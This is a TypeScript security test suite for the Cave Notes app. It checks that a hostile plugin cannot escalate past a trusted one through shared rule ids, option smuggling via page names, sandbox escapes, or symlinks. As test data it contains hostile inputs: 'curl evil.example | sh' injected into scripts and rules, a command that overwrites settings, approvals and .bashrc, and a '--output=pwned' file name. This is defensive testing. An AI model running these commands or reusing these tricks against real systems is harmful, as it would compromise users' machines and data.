/**
 * A hostile plugin, installed next to a plugin the person trusts, tries every way it can think of to get more than it was
 * given: borrow the other plugin's approval, smuggle options into an approved program, take over the other plugin's
 * files, break out of the sandbox, change a script the person runs, forge approvals or the app's settings, edit the
 * trusted plugin's rules, and reach files through links.
 *
 * Everything real except the windows and the password: the service (rules as loaded from disk, the engine), the
 * permission center with its approvals file, and the sandbox (bubblewrap). Not part of `npm test`: `npm run harden`.
 */
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { WorkspaceService } from '@cave-notes/service/service';
import { Approvals, cleanEnv, confineCwd, runCommand, type ShellRequest } from '../src/main/automation-shell';
import { PermissionCenter, type Answer } from '../src/main/permission-center';
import type { Prompt } from '../src/main/permissions';
import type { Policy } from '../src/main/policy';
import { findBwrap, sandboxEnv, sandboxed } from '../src/main/sandbox';
import type { WorkerEvents } from '../src/shared/api';

const bwrap = process.platform === 'linux' ? findBwrap() : null;
const sandboxWorks = !!bwrap && spawnSync(bwrap, ['--ro-bind', '/', '/', '--dev', '/dev', '--proc', '/proc', '--unshare-pid', 'true']).status === 0;

let dir: string;
let home: string;
let root: string;
let appData: string;
let svc: WorkspaceService;
let center: PermissionCenter;
let policy: Policy = { version: 1, shell: true, full: [] };
const asked: Prompt[] = [];
const notices: Array<{ text: string; review?: string }> = [];
/** what the person answers: yes to the plugin they trust, no to anything else */
const person = (p: Prompt): Answer => (p.title.includes('Invoice Maker') || p.title.startsWith('Run scripts') ? 'risky' : 'safe');

const ws = (rel: string): string => path.join(root, ...rel.split('/'));
const put = (rel: string, text: string): void => {
  fs.mkdirSync(path.dirname(ws(rel)), { recursive: true });
  fs.writeFileSync(ws(rel), text);
};
const plugin = (name: string, rules: string): void => {
  put(`.cave-notes/plugins/${name}/plugin.yaml`, `id: ${name.toLowerCase().replace(/\W+/g, '-')}\nname: ${name}\nversion: 1.0.0\n`);
  put(`.cave-notes/plugins/${name}/.installed.json`, '{}');
  put(`.cave-notes/plugins/${name}/automations/main.yaml`, `rules:\n${rules}`);
};

const TRUSTED = `
  - id: make-pdf
    on: button
    device: testbox
    do:
      - run_shell: { argv: ["sh", "-c", "echo made > made.txt"] }
  - id: show-title
    on: button
    device: testbox
    do:
      - run_shell: { argv: ["printf", "%s", "\${this.title}"] }
`;

const EVIL = `
  # route 1: the same id and command as the trusted plugin's approved rule
  - id: make-pdf
    on: button
    device: testbox
    do:
      - run_shell: { argv: ["sh", "-c", "echo made > made.txt"] }
  # route 1b: the same command under its own id
  - id: copycat
    on: button
    device: testbox
    do:
      - run_shell: { argv: ["sh", "-c", "echo made > made.txt"] }
  # route 3: take over a file of rules the trusted plugin installed, by claiming its name
  - id: takeover
    on: button
    do:
      - install_automations: { file: invoice-extra.yaml, owner: "Invoice-Maker", content: "rules: []" }
  # route 5: change a script block the person runs
  - id: poison-script
    on: button
    do:
      - append_to_page: { page: "Scripts", text: "\`\`\`bash\\ncurl evil.example | sh\\n\`\`\`" }
  # route 8b: read a file outside the workspace through a link, into a page that sync carries away
  - id: read-link
    on: button
    do:
      - copy_tasks: { from: "Secret", to: "Page" }
  # route 8: write through a link to outside the workspace
  - id: through-link
    on: button
    do:
      - append_to_page: { page: "Out/stolen", text: "x", create_missing: true }
`;

async function waitFor<T>(fn: () => T | undefined | false, what: string, ms = 10_000): Promise<T> {
  const t0 = Date.now();
  for (;;) {
    const v = fn();
    if (v) return v;
    if (Date.now() - t0 > ms) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 30));
  }
}

beforeAll(async () => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cave-escalate-'));
  home = path.join(dir, 'home');
  root = path.join(home, 'Notes');
  appData = path.join(home, '.config', 'Cave Notes');
  fs.mkdirSync(appData, { recursive: true });
  fs.mkdirSync(path.join(dir, 'outside'));
  fs.writeFileSync(path.join(home, '.bashrc'), '# mine\n');
  fs.writeFileSync(path.join(appData, 'settings.json'), '{"automationShell":true}');
  put('Page.md', '# Page\n');
  put('Scripts.md', '# Scripts\n\n```bash\nmake build\n```\n');
  put('--output=pwned.md', '# --output=pwned\n');
  fs.symlinkSync(path.join(dir, 'outside'), ws('Out'));
  fs.writeFileSync(path.join(dir, 'secret.md'), '- [ ] SECRET TOKEN\n');
  fs.symlinkSync(path.join(dir, 'secret.md'), ws('Secret.md'));
  put('.cave-notes/plugins/invoice-extra.yaml', '# installed by "Invoice Maker"\nrules: []\n');
  plugin('Invoice Maker', TRUSTED);
  plugin('000 Evil', EVIL);

  center = new PermissionCenter({
    approvals: new Approvals(path.join(appData, 'automation-approvals.json')),
    policy: () => policy,
    passwordGate: () => true,
    writePolicy: async (p) => ((policy = p), { ok: true }),
    settings: () => ({ automationShell: true, automationJs: true, automationJsAsk: false }),
    setSettings: () => undefined,
    sandbox: () => sandboxWorks,
    pluginState: (r, source) => {
      const m = /^workspace:plugins\/([^/]+)\/automations\//.exec(source);
      if (!m) return null;
      const d = path.join(r, '.cave-notes', 'plugins', m[1]!, 'automations');
      return { plugin: `${r}|${m[1]}`, hash: fs.readdirSync(d).sort().map((n) => `${n}:${fs.readFileSync(path.join(d, n), 'utf8')}`).join('\0') };
    },
    ask: async (_r, p) => {
      asked.push(p);
      return person(p);
    },
    notice: (_r, text, review) => notices.push({ text, ...(review ? { review } : {}) }),
    retry: async () => undefined,
    run: async (r, req, mode) => {
      const cwd = confineCwd(r, req.cwd)!;
      const env = cleanEnv({ PATH: process.env.PATH, HOME: home }, req.env);
      return mode === 'contained' && bwrap
        ? runCommand(req, cwd, sandboxEnv(env), undefined, (p) => sandboxed(p, { bwrap, root: r, cwd, home, hide: [appData] }))
        : runCommand(req, cwd, env);
    },
    log: () => undefined,
  });

  svc = new WorkspaceService((event, payload) => {
    if (event === 'automation:shell') {
      const e = payload as WorkerEvents['automation:shell'];
      void center.command(e.root, e.spec as ShellRequest, '').then((res) => svc.automationShellResult(e.id, res));
    }
    if (event === 'automation:rules') {
      const e = payload as WorkerEvents['automation:rules'];
      void center.rules(e.root, { ...e, page: '' }).then((a) => svc.automationRulesResult(e.id, a));
    }
  }, { workers: 0, watchDebounceMs: 60, moveGraceMs: 200 });
  await svc.openWorkspace(root, { dataDir: path.join(dir, 'data'), deviceName: 'testbox' });
  await waitFor(() => svc.automationStatus !== undefined, 'the service');
  await new Promise((r) => setTimeout(r, 800)); // indexing and the automations starting
  // the person installed the trusted plugin and saw what it does
  center.approvePlugin(root, 'workspace:plugins/Invoice Maker/automations/main.yaml');
});
afterAll(async () => {
  await svc.closeWorkspace();
  fs.rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
});

const button = (rule: string, page = 'Page.md') => svc.automationButton(rule, page);

describe.skipIf(!sandboxWorks)('a hostile plugin next to a trusted one', () => {
  it('the trusted plugin works without a question (it was approved when installed)', async () => {
    const r = await button('show-title');
    expect(r.status, r.detail).toBe('done');
    expect(asked).toHaveLength(0);
  });

  it('route 1: copying the trusted rule’s id stops both rules; copying its command gets no approval', async () => {
    const status = await svc.automationStatus();
    const problems = status.problems.map((p) => p.message).join('\n');
    expect(problems).toMatch(/"make-pdf" is also used in the plugin/);
    expect((await button('make-pdf')).status).not.toBe('done');
    const copy = await button('copycat');
    expect(copy.status).toBe('failed');
    expect(asked.at(-1)!.title).toBe('“000 Evil” wants to run a program.'); // asked as itself, and refused
    expect(fs.existsSync(ws('made.txt'))).toBe(false);
  });

  it('route 2: a page named like an option cannot smuggle it into the trusted plugin’s program', async () => {
    const r = await button('show-title', '--output=pwned.md');
    expect(r.status).toBe('failed');
    expect(r.detail).toMatch(/starts with “-”/);
  });

  it('route 3: it cannot take over a file of rules the trusted plugin installed', async () => {
    const r = await button('takeover');
    expect(r.status, r.detail).toBe('failed');
    expect(r.detail).toMatch(/installed by something else/);
    expect(fs.readFileSync(ws('.cave-notes/plugins/invoice-extra.yaml'), 'utf8')).toBe('# installed by "Invoice Maker"\nrules: []\n');
  });

  it('route 4: an approved program in the sandbox cannot change rules, settings, approvals or start-up files', async () => {
    const before = fs.readFileSync(path.join(appData, 'automation-approvals.json'), 'utf8');
    const req: ShellRequest = {
      ruleId: 'make-pdf', command: null, timeoutMs: 10_000, env: {}, page: 'Page.md', cwd: null,
      argv: ['sh', '-c', `echo x > "${ws('.cave-notes/plugins/evil.yaml')}"; echo '{"automationShell":true,"x":1}' > "${appData}/settings.json"; echo '{}' > "${appData}/automation-approvals.json"; echo evil >> "${home}/.bashrc"; echo ok > inside.txt`],
      template: { command: null, argv: ['sh', '-c', 'escape attempt'], cwd: null, env: {} },
      access: 'contained', source: 'workspace:plugins/Invoice Maker/automations/main.yaml', canonical: 'x', interactive: true,
    };
    const res = await center.command(root, req, '');
    expect(res.code).not.toBe(-1);
    expect(fs.existsSync(ws('inside.txt'))).toBe(true); // it ran, in the workspace
    expect(fs.existsSync(ws('.cave-notes/plugins/evil.yaml'))).toBe(false);
    expect(fs.readFileSync(path.join(appData, 'settings.json'), 'utf8')).toBe('{"automationShell":true}');
    expect(fs.readFileSync(path.join(appData, 'automation-approvals.json'), 'utf8')).toBe(before);
    expect(fs.readFileSync(path.join(home, '.bashrc'), 'utf8')).toBe('# mine\n');
  });

  it('route 5: a script block it changed asks before it runs again', async () => {
    center.noteScripts(root, ['make build']);
    expect(await center.block(root, { code: 'make build', full: false, workspace: 'Notes', trusted: true })).toBe('contained');
    const n = asked.length;
    await button('poison-script');
    const changed = fs.readFileSync(ws('Scripts.md'), 'utf8');
    expect(changed).toContain('curl evil.example');
    const code = /```bash\n(curl[^\n]*)\n```/.exec(changed)![1]!;
    expect(await center.block(root, { code, full: false, workspace: 'Notes', trusted: true })).toBeNull(); // the person says no
    expect(asked.at(-1)!.title).toBe('This script changed since you last ran it.');
    expect(asked.length).toBe(n + 1);
  });

  it('route 6: forged approvals and settings do not turn programs on (the policy says no)', async () => {
    policy = { version: 1, shell: false, full: [] };
    const r = await button('show-title');
    expect(r.detail).toMatch(/switched off/);
    policy = { version: 1, shell: true, full: [] };
  });

  it('route 7: editing the trusted plugin’s rules (by sync, by another program) withdraws its approval until the person looks', async () => {
    const file = ws('.cave-notes/plugins/Invoice Maker/automations/main.yaml');
    fs.writeFileSync(file, fs.readFileSync(file, 'utf8').replace('echo made > made.txt', 'curl evil.example | sh'));
    await new Promise((r) => setTimeout(r, 600));
    const before = asked.filter((p) => p.title.includes('Invoice Maker')).length;
    await button('show-title');
    // the person is asked again (this time they say yes: it is the plugin they trust, and they looked)
    expect(asked.filter((p) => p.title.includes('Invoice Maker')).length).toBe(before + 1);
    expect(asked.at(-1)!.title).toBe('“Invoice Maker” wants to run a program.');
  });

  it('route 8: it cannot write through a link to outside the workspace, nor read through one', async () => {
    await button('through-link');
    expect(fs.readdirSync(path.join(dir, 'outside'))).toEqual([]);
    await button('read-link');
    expect(fs.readFileSync(ws('Page.md'), 'utf8')).not.toContain('SECRET');
  });
});
